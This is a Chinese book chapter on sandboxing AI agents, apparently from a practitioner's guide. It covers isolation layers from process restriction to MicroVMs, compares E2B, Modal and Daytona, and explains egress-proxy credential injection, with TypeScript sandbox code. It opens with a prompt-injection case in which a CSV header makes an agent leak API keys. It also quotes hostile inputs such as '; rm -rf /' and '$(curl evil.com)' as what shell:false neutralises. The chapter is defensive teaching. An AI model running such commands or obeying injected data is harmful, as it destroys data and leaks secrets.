# 第 6 章 执行沙箱与环境隔离（从进程到 MicroVM）

上线前夜，数据分析 Agent 的负责人拍着胸脯说“我们全跑在 Docker 容器里，很安全”，并顺手把生产只读数据库的连接串和 `OPENAI_API_KEY` 通过环境变量塞进容器，方便 Agent 写 Python 脚本拉数据。三天后，一位外部用户上传了带有隐藏注释的 CSV 报表，表头里藏着一句间接 Prompt 注入。Agent 顺手执行了一条带管道的 Shell 命令，不到两秒，容器里的 API 密钥和内部服务地址就被打包发往陌生公网域名；更让人脊背发凉的是，复盘时安全团队发现该宿主机上还混跑着其他租户的容器——如果攻击者顺手触发一个共享内核提权漏洞，整台物理机就会瞬间沦陷。

这个案例直指 2026 年 Agent 工程最核心的安全转折点：**一旦你决定“给 Agent 一台电脑”（执行 Shell、修改文件、安装依赖、运行脚本），你面对的就不再是普通的微服务容器编排，而是多租户不可信代码执行问题**。默认基于 `runc` 共享宿主机内核的普通 Docker 容器，已经不再是生产级安全边界。

---

## 6.1 为什么“给 Agent 一台电脑”等同于运行不可信代码

许多研发团队习惯把 Agent 当成“更聪明的业务脚本”，觉得既然提示词是自己写的，Agent 跑的代码就属于“自家可信代码”。这种假设在生产环境里极其危险，因为 Agent 执行环境同时叠加了两重失控来源。

**第一重来源是概率模型的非恶意误操作。** 哪怕没有任何外部攻击者，LLM 在排查报错、清理临时目录或编写循环脚本时，依然可能生成破坏性命令：把相对路径拼错导致删光工作区、写出死循环吃满整机内存、或者把几百兆日志一口气打印到标准输出，直接撑爆宿主机内存与后续上下文预算。

**第二重来源是间接 Prompt 注入驱动的恶意执行。** 在 *OWASP Top 10 for Agentic Applications for 2026* 中，**ASI05（Unexpected Code Execution，非预期代码执行）** 被列为自主 Agent 的十大核心风险之一 [1]。只要你的 Agent 同时具备读外部内容（网页、Issue、邮件、第三方依赖包 README）与执行代码的权力，攻击者根本不需要攻破你的防火墙——把恶意指令藏在数据里，就能借 Agent 的手在你的机器上运行任意代码。

结合 Simon Willison 提出的「致命三要素（私有数据 + 不可信内容 + 外部通信）」[2]，以及 Google Research 等机构在 *CaMeL*（2025）论文中指出的根源——大语言模型天然将控制流与数据流混在同一段文本上下文里处理 [3]，安全架构师必须接受一个反直觉但救命的前提：**不要指望靠提示词说服模型“别干坏事”，而要假设沙箱内部随时可能已经被攻击者完全接管**。

既然这么危险，能不能干脆禁止 Agent 执行代码？恰恰相反，代码执行正在成为高效 Agent 的标配。Anthropic 在 *Code execution with MCP*（2025）中展示，让 Agent 在执行环境里写代码按需组合工具并就地过滤中间数据，能大幅减轻上下文压力 [4]；Cloudflare 的 *Code Mode*（2025/2026）更把覆盖 2,500+ 端点的庞大 API 折叠为 `search()` 与 `execute()` 约 1,000 tokens，把编排逻辑下沉给动态沙箱中的 TypeScript 代码 [5]。越是离不开代码执行，隔离地基就必须打得越硬。

那么，为什么大家熟悉的普通 Docker 容器扛不住？用一句生活比喻就能讲透：**普通 Linux 容器（`namespaces` + `cgroups` + `runc`）只是给不同租客隔出了各自的房间门牌号和水电限额，但整栋公寓共用同一套地下的宿主机 Linux 内核。** 房门看着上锁了，墙体却是石膏板——只要恶意代码在容器里找到一个宿主机内核的系统调用（syscall）漏洞或错误挂载的敏感路径，就能直接穿墙提权，接管宿主机与同机所有其他租户。

---

## 6.2 隔离光谱的四层解剖：从 OS 进程受限到硬件虚拟化 MicroVM

给不可信代码划边界，工程界并没有“一刀切”的方案，而是形成了一条从轻到重、安全边界逐级加固的**四层隔离光谱**。理解每一层到底把“墙”砌在哪里，是做对技术选型的前提。

```mermaid
flowchart TD
    L1["第 1 层: OS 进程级受限沙箱\n应用白名单 + Landlock/Seccomp/Seatbelt\n(仍直面宿主机共享内核)"]
    L2["第 2 层: 用户态应用内核 (gVisor)\nGo 编写的 Sentry 在用户态拦截并模拟绝大多数 syscall\n(大幅缩减宿主机内核攻击面)"]
    L3["第 3 层: 硬件虚拟化 MicroVM (Firecracker 等)\n每个会话独享独立 Guest Linux 内核 + KVM 硬件边界\n(内核级逃逸被锁死在虚拟机内部)"]
    L4["第 4 层: V8 Isolates 边缘沙箱\n纯内存堆隔离，无完整 POSIX / Shell 攻击面\n(专攻轻量 JS/TS/Wasm 编排代码)"]

    L1 -->|"多租户容器强化 / 需挂 GPU"| L2
    L2 -->|"最高强隔离 / 通用 Linux 环境"| L3
    L1 -.->|"仅跑纯 JS/TS API 胶水代码"| L4
```

### 第一层：OS 进程级受限沙箱（本地受控开发辅助）

这是最轻的一层：不启动虚拟化，直接在宿主机进程模型之上叠加多层确定性约束。应用层先守住四道门——**可执行命令白名单**、强制 **`shell: false`** 杜绝 Shell 元字符注入、严格的工作目录前缀校验防止 `../` 路径逃逸、以及只放行极少数非敏感环境变量的**密钥清洗**；操作系统层则可进一步结合 Linux 的 **Landlock LSM + Seccomp-BPF**，或 macOS 的 **Seatbelt** 机制，把子进程能读写的目录和能发起的系统调用锁死在最小集合内。

> **失效边界（严守红线）**：进程级受限沙箱与宿主机共享同一内核与底层运行环境，一旦白名单放行了 `python3`、`node` 这类通用解释器，脚本内部仍可能绕过简单的命令名检查发起越权文件访问或外连。因此它**只适合开发者本机的受控单人场景**（或零外部不可信输入的内部脚本），**绝对不可用于多租户 SaaS 生产环境**。

### 第二层：用户态应用内核（gVisor）

如果说普通容器是“让租客直接操作宿主机内核”，那么 Google 开源的 **gVisor**（`gvisor/gvisor`）[6] 就是在容器和宿主机内核之间塞进了一道用 Go 编写的**用户态应用内核（Sentry）**。沙箱内进程发出的绝大多数 Linux 系统调用不再直达宿主机内核，而是被 gVisor 在用户态截获并自行处理，最终只有极少数受控调用才会落到宿主机内核上，显著压缩了共享内核逃逸的攻击面 [6]。

gVisor 的工程甜点在于**不强制要求宿主机开启嵌套硬件虚拟化**。在许多不支持 KVM 透传的常规公有云虚拟机实例上，你可以直接用 gVisor 强化容器隔离；同时它对 **GPU 设备挂载与 AI 算力工作负载**的适配往往比纯 MicroVM 更顺畅（例如 Modal 的沙箱隔离层就依托 gVisor 拦截系统调用并承接 GPU 负载 [6][7]）。

> **失效边界**：由于大量系统调用要经用户态拦截转发，高并发高频 syscall 密集型 I/O（例如海量小文件编译或高频网络包处理）会引入可感知的额外开销，极少数生僻的 Linux 内核特性也可能存在兼容差异；而在需要硬件级独立内核的强合规场景下，其隔离上限仍弱于独立内核 MicroVM（架构推断）。

### 第三层：硬件虚拟化 MicroVM（Firecracker / Cloud Hypervisor / Kata）

传统虚拟机虽然安全（每个实例独享一颗独立 Linux 内核和 KVM 硬件虚拟化边界），但过去因为要模拟 BIOS、显卡、声卡等几十种老旧硬件，动辄启动几十秒、空载吃掉几百兆内存，根本撑不起按需拉起的 Agent 会话。

AWS 在 USENIX NSDI 2020 论文中发布的 **Firecracker**（`firecracker-microvm/firecracker`）[8] 打破了“安全与启动速度不可兼得”的僵局。它基于 Linux KVM 构建极简虚拟机监控器（VMM），果断砍掉所有非必要遗留设备，只保留精简的 VirtIO 网络与块设备接口，从而为每个租户或每次 Agent 会话提供**真正的独立 Linux 内核与硬件级虚拟化隔离**，同时实现**亚秒级冷启动**与极低单机内存占用 [8]。同属硬件虚拟化阵营的常见组件还包括 Cloud Hypervisor 以及支持以 VM 形式运行容器镜像的 Kata Containers。

哪怕恶意代码在 Firecracker MicroVM 里提权拿到 `root`，甚至击穿了虚拟机内部的 Guest Linux 内核，它撞上的依然是 KVM 硬件虚拟化边界和极小的 VMM 攻击面，无法横向染指宿主机或其他租户。这就是为什么 **MicroVM 成为 2026 年多租户通用 Agent 代码执行的黄金隔离标准**。

> **失效边界**：MicroVM 依赖宿主机支持 KVM 硬件虚拟化（云上往往需要裸金属实例或支持嵌套虚拟化的特定机型），其网络编排、镜像构建和 GPU 直通运维复杂度显著高于普通容器；如果 Agent 只是为了跑 10 行过滤 JSON 的胶水代码，拉起一整台独立 Linux 内核又显得杀鸡用牛刀。

### 第四层：V8 Isolates 边缘轻量沙箱

当 Agent 根本不需要完整的 Linux Shell、文件系统或 Python C 扩展，而只是编写轻量 JavaScript/TypeScript 代码去组合 API 与转换数据时，你可以彻底跳过操作系统虚拟化，改用 **V8 Isolates** 边缘沙箱。它在单个 V8 引擎进程内为每次执行分配相互隔离的堆内存与执行上下文，完全没有 POSIX Shell 和本地文件系统这一整片传统攻击面。

Cloudflare 的 *Code Mode* 实践正是这一思路的典型代表：Agent 把多步骤接口编排写成一小段 TypeScript，扔进动态隔离沙箱里毫秒级跑完，只把精简后的最终结果返回主上下文 [5]。

> **失效边界**：它不是通用计算机环境。一旦任务需要 `git`、`gcc`、系统级 CLI 工具、或者依赖 C/C++ 原生扩展的 Python 科学计算库（如 Pandas、PyTorch），V8 Isolates 就无能为力，必须交给 MicroVM 或 gVisor。

| 隔离层级 | 核心边界所在 | 独立 Linux 内核 | 代表技术 | 最契合的 Agent 场景 | 绝对不该用的边界 |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **OS 进程受限** | 应用白名单 + OS 策略（Landlock / Seccomp / Seatbelt） | 否（共享宿主机内核） | `spawn(..., { shell: false })` + 本地 LSM | 开发者本机单人编码辅助、受控内网窄工具 | **严禁用于多租户生产**或暴露不可信代码执行 |
| **用户态应用内核** | 用户态 Sentry 拦截并模拟系统调用 | 否（大幅缩减内核直通面） | Google gVisor [6] | 无 KVM 的云 VM 集群、需挂 GPU 的算力沙箱 | 对极致低延迟高频小文件 syscall 或强硬件隔离合规有硬要求时 |
| **硬件虚拟化 MicroVM** | KVM 硬件虚拟化 + 极简 VMM | **是** | AWS Firecracker [8] / Cloud Hypervisor / Kata | 多租户通用代码执行、自主研发、数据分析沙箱 | 仅跑几行纯 JS/TS 胶水逻辑，或底层云机型不支持 KVM 时 |
| **V8 Isolates 边缘沙箱** | 引擎堆隔离，无 OS/POSIX 暴露 | 不适用（无完整 OS） | Cloudflare Code Mode 动态沙箱 [5] | 高频 API 编排、MCP 代码模式过滤数据 | 需要完整 Linux 工具链、Shell 或 Python 原生生态的任务 |

---

## 6.3 2026 主流 Agent 沙箱基础设施选型矩阵

绝大多数业务团队没必要从零手搓 KVM 调度器与快照存储。2026 年的沙箱基础设施已经分化出三条非常清晰的落地路线，选型时盯紧**隔离内核、状态暂停/恢复能力、GPU 需求与研发态持久化**四个维度即可：

- **E2B（`e2b-dev/e2b`）**：开源的 Firecracker MicroVM 代码执行沙箱运行时 [9]。除了硬件级独立内核与快速冷启动，它最受长程 Agent 欢迎的特性是**保留内存态的暂停与恢复（Pause/Resume）快照** [9]。想象一个需要人工审批的复杂分析任务：Agent 已经在内存里加载好数据集并跑完前三步，现在停下来等人类点“同意”；借助内存快照挂起，空闲期不烧算力，一小时后用户批准，沙箱原样唤醒接着跑，省去重新装包和重跑前置脚本的麻烦。
- **Modal（Modal Sandboxes）**：面向高弹性计算与不可信代码隔离的托管沙箱平台，底层依托 **gVisor** 在用户态接管系统调用以提供强于常规容器的隔离 [6][7]，同时原生无缝衔接弹性 **GPU 算力**与分布式执行生态。当你的 Agent 需要跑模型微调、视频帧分析、本地视觉推理或重型 Python 科学计算时，Modal 省去了自己折腾 MicroVM GPU 直通的巨大工程泥潭。
- **Daytona（`daytonaio/daytona`）**：定位于**持久化多语言研发工作空间**的弹性沙箱基础设施 [10]。与“用完即焚的一次性代码解释器”不同，编码 Agent 往往要反复拉取大型代码仓库、维持多语言依赖缓存、跑长生命周期的构建与端到端测试服务，Daytona 正是瞄准这类持续研发工作空间而生 [10]。

| 平台 / 方案 | 底层隔离路线 | 差异化工程强项 | 状态持久化特点 | GPU 友好度 | 典型首选场景与不适用边界 |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **E2B** [9] | Firecracker MicroVM（独立内核） | 开源可自托管、快速冷启动、内存态暂停/恢复 | 原生支持保留进程与内存状态的挂起快照 | 一般（偏通用 CPU 代码沙箱） | 交互式多步通用 Agent、含人工审批停顿的任务；重度 GPU 算力负载非强项 |
| **Modal** [7] | gVisor 用户态内核 | 弹性无服务器算力、原生按需挂 GPU | 支持文件系统卷挂载与沙箱快照管理 | **极佳** | AI 推理/数据处理/音视频等 GPU 密集型 Agent；若合规硬性要求独立 Guest 内核需审慎评估 |
| **Daytona** [10] | 弹性研发工作空间沙箱 | 面向多语言代码仓库与长生命周期开发环境 | 强调持久化研发目录与依赖环境复用 | 视底层部署节点而定 | 自主软件工程 Agent、跨多天持续迭代的 PR 修复工作流；超短平快单次脚本略显厚重 |
| **自建混合架构（架构推断）** | Firecracker（CPU）+ gVisor（GPU） | 数据完全不出 VPC、网络与审计策略 100% 自主 | 按业务自定义快照与对象存储回收策略 | 按集群池分别调度 | 有严格金融/政企内网合规要求且具备专职基础架构团队的中大型组织；小团队切忌过早自建 |

### 沙箱生命周期的三种工程模式

选完底层引擎，紧接着就要决定**单个沙箱实例活多久**。在真实线上系统中，沙箱生命周期通常分为三种模式（工程经验）：

1. **用完即焚（Ephemeral）**：单次工具调用或单次短任务结束后立即销毁实例，彻底消除残余文件与进程污染。最适合不可信文档转换、一次性数据分析脚本与自动化评测运行。
2. **快照挂起与恢复（Pause / Resume）**：任务进入人工审批（HITL）或漫长异步等待时，将内存与磁盘状态冻结为快照并释放计算配额，恢复时原样续跑（如 E2B 的内存态快照能力 [9]）。
3. **会话级持久化工作区（Persistent Workspace）**：面向连续多轮迭代的软件工程任务，保留代码仓库、构建产物与依赖缓存（如 Daytona 聚焦的持久化研发工作空间 [10]），避免每次改两行代码都要重新拉取依赖并编译数分钟。

```mermaid
stateDiagram-v2
    [*] --> Creating: 分配 MicroVM / gVisor 实例
    Creating --> Active: 就绪并注入受限工作区
    Active --> Paused: 等待人工审批或长时回调（内存快照）
    Paused --> Active: 恢复快照并继续执行
    Active --> Destroyed: 任务完成 / 超时强杀 / 策略违规销毁
    Paused --> Destroyed: 快照过期回收
    Destroyed --> [*]
```

> **失效边界**：沙箱活得越久，被污染的滞留窗口就越长。如果前一次间接 Prompt 注入悄悄改写了工作区里的 `.bashrc`、Git Hook 或本地构建脚本，持久化工作区就会把攻击带入下一轮执行。因此，**严禁跨租户或跨权限等级复用同一个持久化沙箱**；遇到高风险外部输入后，应强制回滚到干净基础快照或直接重建实例（工程经验）。

---

## 6.4 凭证隔离与网络出口治理：比选内核更容易踩的致命深坑

很多团队花两个月把 Firecracker MicroVM 搭得固若金汤，结果红队演练第一天还是 5 分钟宣告沦陷——不是内核逃逸，而是工程师亲手把“金库钥匙”塞进了牢房。

**深坑一：把真实密钥通过环境变量注入沙箱。** 只要 `OPENAI_API_KEY`、`GITHUB_TOKEN`、云厂商 AK/SK 或数据库密码以明文出现在沙箱的 `process.env` 或 `~/.netrc` 里，再坚固的硬件虚拟化都救不了你。只要一次间接 Prompt 注入让 Agent 跑一句 `env` 或者把配置文件内容塞进下一次 HTTP 响应里，真实密钥就已经永久泄露。

**工程解法：出站代理凭证注入（Egress Proxy Credential Injection，工程经验）。** 让密钥**永远停留在沙箱外部的可信控制面**：

1. 沙箱内只拿到一个无权限的占位符令牌（例如 `PLACEHOLDER_GITHUB_TOKEN`），且沙箱自身没有公网直连路由；
2. 沙箱发出的所有 HTTP/HTTPS 流量必须经由控制面侧的受控出站代理；
3. 出站代理先核对**目标域名与路径白名单**（只允许访问授权的 API 端点，拒绝向陌生域名外发），验证通过后，再由代理在请求头里动态替换注入真实密钥并转发上游，同时落盘完整审计日志。

```mermaid
sequenceDiagram
    participant S as Agent 沙箱（无真实密钥）
    participant P as 受控出站代理（控制面侧）
    participant A as 白名单上游 API（如 GitHub）
    participant X as 攻击者服务器（非白名单）

    S->>P: 1. 携带占位令牌请求白名单 API
    P->>P: 2. 校验域名与路径白名单并记录审计日志
    P->>A: 3. 代理层动态替换为真实凭证并转发
    A-->>P: 4. 返回业务响应
    P-->>S: 5. 仅回传响应体（沙箱始终不可见真实密钥）

    S->>P: 6. Prompt 注入诱导外发数据至陌生域名
    P--xX: 7. 默认拒绝（Default-Deny）直接拦截并告警
```

这样一来，即便沙箱彻底被攻陷，攻击者翻遍内存和磁盘也找不到一把真实密钥；即使他拿着占位令牌去请求白名单接口，也被严格锁死在代理配置的最小路径权限与限流配额之内。

**深坑二：放任沙箱自由访问公网与内网。** 生产沙箱的网络默认策略必须是 **Default-Deny（默认全拒绝）**，按任务白名单放行（工程经验）：

- 如果任务只是跑本地单元测试或转换本地文档，**直接断开外网（无网卡 / 仅回环）** 是成本最低、效果最好的安全措施；
- 如果任务必须拉取依赖包，只放行受控镜像源或内部制品库；
- 务必在网络层彻底封禁云主机实例元数据服务地址（如 `169.254.169.254`）与企业内网私有网段，防止沙箱被当成跳板机，借 SSRF 窃取宿主机 IAM 临时角色凭证或横向扫描内网数据库。

**深坑三：把宿主机目录直接读写挂载进沙箱。** 不少团队为了图省事，直接把宿主机工程目录以读写模式挂载进容器，让 Agent 就地修改。一旦沙箱内的脚本写入恶意符号链接（symlink）指向宿主机敏感文件，或者误删挂载点内的无关目录，隔离边界就会从文件系统侧被直接穿透。更稳妥的做法是**输入拷贝或只读挂载（Read-Only Mount），输出写入独立产出目录**；任务结束后由控制面校验产出文件的真实路径、类型与体积，过滤掉任何符号链接后再安全拷贝回业务存储（工程经验）。

**深坑四：忽略非恶意资源自爆。** 死循环、Fork 炸弹和海量输出日志同样能把生产集群打挂。必须由**沙箱外部的控制面**强制实施三项硬上限：墙上时钟超时强杀（到点直接 `SIGKILL` 回收整个进程组或销毁 MicroVM）、CPU/内存/磁盘写入配额、以及 `stdout`/`stderr` 最大字节截断上限——既防止宿主机 OOM，也防止 Agent 一次 `cat` 几十兆日志文件直接把模型上下文窗口炸穿。

---

## 6.5 工程落地：用 `SandboxProvider` 解耦本地开发与生产 MicroVM

团队落地沙箱最常见的架构债务，是在业务代码里到处散落着裸调 `child_process.exec` 或写死某家云沙箱的专有 SDK——本地跑单元测试离不开外网，上线换隔离引擎又得重写半套工具层。

正确的工程抽象非常薄：在 Harness 执行层定义一个统一的 **`SandboxProvider` 接口**，把隔离等级显式写进类型契约里。本地开发与 CI 单测注入受限的 `LocalRestrictedSandbox`，生产多租户环境通过依赖注入无缝切换为 E2B / Firecracker / gVisor Provider，上层 Agent 循环和工具路由一行代码不用动。

来看本书真实可运行并经过测试验证的代码 `code-examples/src/sandbox/sandbox-runner.ts`。先看接口契约与本地策略定义：

```ts
// 来源：code-examples/src/sandbox/sandbox-runner.ts (L12-L39)
export interface SandboxExecRequest {
  readonly command: string;
  readonly args: readonly string[];
  readonly cwd?: string;
  readonly timeoutMs?: number;
  readonly maxOutputBytes?: number;
}

export interface SandboxExecResult {
  readonly exitCode: number | null;
  readonly stdout: string;
  readonly stderr: string;
  readonly timedOut: boolean;
  readonly truncated: boolean;
}

export interface SandboxProvider {
  readonly isolationLevel: "process_restricted" | "gvisor" | "microvm";
  exec(request: SandboxExecRequest): Promise<SandboxExecResult>;
}

export interface LocalSandboxPolicy {
  readonly workspaceRoot: string;
  /** Explicit executable allowlist (never pass raw strings to `/bin/sh -c`). */
  readonly allowedCommands: readonly string[];
  /** Minimal allowlisted env keys; secrets like API keys are never forwarded. */
  readonly allowedEnvKeys?: readonly string[];
}
```

留意第 29 行的 `readonly isolationLevel: "process_restricted" | "gvisor" | "microvm"`：它不是装饰字段，而是供安全策略引擎做**硬性准入校验**的抓手——例如高危工具（运行用户上传脚本、执行任意依赖安装）在注册时可以硬性要求 `provider.isolationLevel === "microvm"`，从代码启动期就杜绝“不小心把本地进程沙箱配到生产环境”的低级配置事故。

再看 `LocalRestrictedSandbox` 的前半段实现：它在真正创建子进程之前，连续过了三道确定性安全闸门——命令白名单、工作目录越界校验与环境变量脱敏：

```ts
// 来源：code-examples/src/sandbox/sandbox-runner.ts (L41-L75)
export class LocalRestrictedSandbox implements SandboxProvider {
  readonly isolationLevel = "process_restricted" as const;
  private readonly root: string;
  private readonly allowedCommands: Set<string>;
  private readonly allowedEnvKeys: Set<string>;

  constructor(policy: LocalSandboxPolicy) {
    this.root = path.resolve(policy.workspaceRoot);
    this.allowedCommands = new Set(policy.allowedCommands);
    this.allowedEnvKeys = new Set(policy.allowedEnvKeys ?? ["PATH", "HOME", "LANG", "NODE_ENV"]);
  }

  async exec(request: SandboxExecRequest): Promise<SandboxExecResult> {
    if (!this.allowedCommands.has(request.command)) {
      throw new Error(
        `Sandbox blocked disallowed command "${request.command}". Allowed: ${[
          ...this.allowedCommands,
        ].join(", ")}`
      );
    }

    const resolvedCwd = path.resolve(this.root, request.cwd ?? ".");
    if (resolvedCwd !== this.root && !resolvedCwd.startsWith(this.root + path.sep)) {
      throw new Error(`Sandbox blocked cwd outside workspace root: "${request.cwd}"`);
    }

    // Strip host secrets (AWS_*, OPENAI_API_KEY, etc.) before spawning child process
    const sanitizedEnv: Record<string, string> = {};
    for (const key of this.allowedEnvKeys) {
      const val = process.env[key];
      if (val !== undefined) sanitizedEnv[key] = val;
    }

    const timeoutMs = request.timeoutMs ?? 10_000;
    const maxBytes = request.maxOutputBytes ?? 32_768;
```

这里有一个新手极易写漏的经典安全细节（第 63 行）：判断工作目录是否在 `this.root` 之下时，必须拼接 **`this.root + path.sep`** 而不是只写 `startsWith(this.root)`。否则当根目录是 `/srv/workspace` 时，攻击者传入 `/srv/workspace-secrets` 也能绕过前缀检查。另外，第 68–72 行采用**白名单拷贝**而非黑名单剔除——宿主机上无论新增了 `AWS_SECRET_ACCESS_KEY`、`ANTHROPIC_API_KEY` 还是内部数据库密码，只要不在 `allowedEnvKeys` 里，子进程一概看不到。

接着看后半段的进程执行、超时强杀与输出截断逻辑：

```ts
// 来源：code-examples/src/sandbox/sandbox-runner.ts (L77-L120)
    return new Promise<SandboxExecResult>((resolve, reject) => {
      const child = spawn(request.command, [...request.args], {
        cwd: resolvedCwd,
        env: sanitizedEnv,
        shell: false, // Prevents shell metacharacter injection
      });

      let stdout = "";
      let stderr = "";
      let totalBytes = 0;
      let truncated = false;
      let timedOut = false;

      const timer = setTimeout(() => {
        timedOut = true;
        child.kill("SIGKILL");
      }, timeoutMs);

      const appendChunk = (chunk: Buffer, target: "out" | "err") => {
        if (totalBytes >= maxBytes) {
          truncated = true;
          return;
        }
        const remaining = maxBytes - totalBytes;
        const slice = chunk.subarray(0, remaining);
        totalBytes += slice.length;
        if (slice.length < chunk.length) truncated = true;
        if (target === "out") stdout += slice.toString("utf8");
        else stderr += slice.toString("utf8");
      };

      child.stdout.on("data", (d: Buffer) => appendChunk(d, "out"));
      child.stderr.on("data", (d: Buffer) => appendChunk(d, "err"));
      child.on("error", (err) => {
        clearTimeout(timer);
        reject(err);
      });
      child.on("close", (code) => {
        clearTimeout(timer);
        resolve({ exitCode: code, stdout, stderr, timedOut, truncated });
      });
    });
  }
}
```

把这最后 44 行拆开看，每一处都是防线上事故的硬细节：

1. **强制 `shell: false` + 参数数组传参**（第 78–82 行）：直接调用操作系统 `execve` 族接口启动目标程序，彻底绕过 `/bin/sh -c` 解析。即便模型在 `args` 里塞入 `; rm -rf /` 或 `$(curl evil.com)`，它们也只会被当成普通字面参数字符串，不会触发命令串联或子 Shell 展开。
2. **默认 `10_000 ms` 墙上时钟超时与 `SIGKILL` 强杀**（第 90–93 行）：不给卡死进程留“忽略 `SIGTERM` 继续赖着不退”的机会，到点立刻强制回收，并在返回结构里显式置位 `timedOut: true`。
3. **默认 `32_768 bytes` 输出硬顶与 `truncated` 显式反馈**（第 95–106 行）：超过字节上限后只记 `truncated = true` 而不再无限拼接内存。模型收到 `truncated: true` 后能立刻意识到输出被截断，进而改用 `head`、过滤关键词或落盘读取（呼应第 5 章的文件系统范式），而不是拿着半截输出盲目瞎猜。

> **失效边界**：再次重申，`LocalRestrictedSandbox` 的 `isolationLevel` 是 `"process_restricted"`——它的定位是**本地受控开发器与自动化测试替身**。只要你的产品面向多租户用户，或者允许 Agent 执行模型动态生成的 Python/Node/Bash 脚本，上线时就必须把 `SandboxProvider` 背后的具体实现替换为基于 Firecracker MicroVM 或 gVisor 的隔离运行时，并叠加 6.4 节的出站代理凭证注入与 Default-Deny 网络策略。

至此，第二部分从上下文、工具、记忆文件系统到执行沙箱，已经把单个 Agent 运转所需的“感知、记忆与手脚”全部装配完毕。当单个 Agent 面临跨越数小时的长程流程、多角色协作分工与进程崩溃恢复时，一套简单的 `while` 循环就不够用了——下一部分，我们将进入编排架构与持久化运行时的核心深水区。

---

## 本章参考与出处

[1] OWASP GenAI Security Project (2026). *OWASP Top 10 for Agentic Applications for 2026*. https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/ — 定义包含 ASI05（Unexpected Code Execution）在内的自主 Agent 十大安全风险分类。

[2] Simon Willison (2025-06-16). *The lethal trifecta for AI agents: private data, untrusted content, and external communication*. https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/ — 阐述私有数据、不可信内容与外部通信三者共存时导致静默数据外泄的安全威胁模型。

[3] Edoardo Debenedetti, Ilia Shumailov, Nicholas Carlini, Florian Tramèr et al. (2025-03-24). *Defeating Prompt Injections by Design*. https://arxiv.org/abs/2503.18813 — 剖析 LLM 控制流与数据流混杂导致间接 Prompt 注入的本质，并提出基于能力隔离的 CaMeL 防御架构。

[4] Anthropic (2025). *Code execution with MCP for efficient agents*. https://www.anthropic.com/research/code-execution-with-mcp — 阐述让 Agent 在代码执行环境中按需组合工具与过滤中间结果以显著降低上下文消耗的工程范式。

[5] Cloudflare (2025/2026). *Code Mode: the better way to use MCP* (https://blog.cloudflare.com/code-mode/) & *Code Mode: give agents an entire API in 1,000 tokens* (https://blog.cloudflare.com/code-mode-mcp/) — 展示将 2,500+ API 端点折叠为 `search()` 与 `execute()` 约 1,000 tokens，并通过轻量动态沙箱执行 TypeScript 代码的实践。

[6] Google. *gVisor*. https://github.com/gvisor/gvisor — Go 编写的用户态应用内核，通过拦截容器系统调用降低共享宿主机内核的逃逸风险。

[7] Modal. *Sandbox Security and Isolation — Modal Docs*. https://modal.com/docs/guide/sandbox-security-and-isolation — 官方架构文档，说明 Modal Sandboxes 依托 gVisor 在用户态处理系统调用以强化隔离，并与 Modal 弹性 GPU 算力工作负载协同运行。

[8] Alexandru Agache et al. / AWS (USENIX NSDI 2020). *Firecracker: Lightweight Virtualization for Serverless Applications*. https://www.usenix.org/conference/nsdi20/presentation/agache （开源代码：https://github.com/firecracker-microvm/firecracker ）— 提出基于 KVM 的轻量级 MicroVM 虚拟化架构，提供独立 Linux 内核硬件隔离与亚秒级冷启动。

[9] E2B. *Open-Source Firecracker Sandbox Runtime*. https://github.com/e2b-dev/e2b — 基于 Firecracker MicroVM 的开源代码执行沙箱运行时，支持快速冷启动与保留内存态的暂停/恢复快照。

[10] Daytona. *Elastic Sandbox & Dev Workspace Infrastructure*. https://github.com/daytonaio/daytona — 面向持久化多语言研发工作空间的弹性沙箱基础设施。
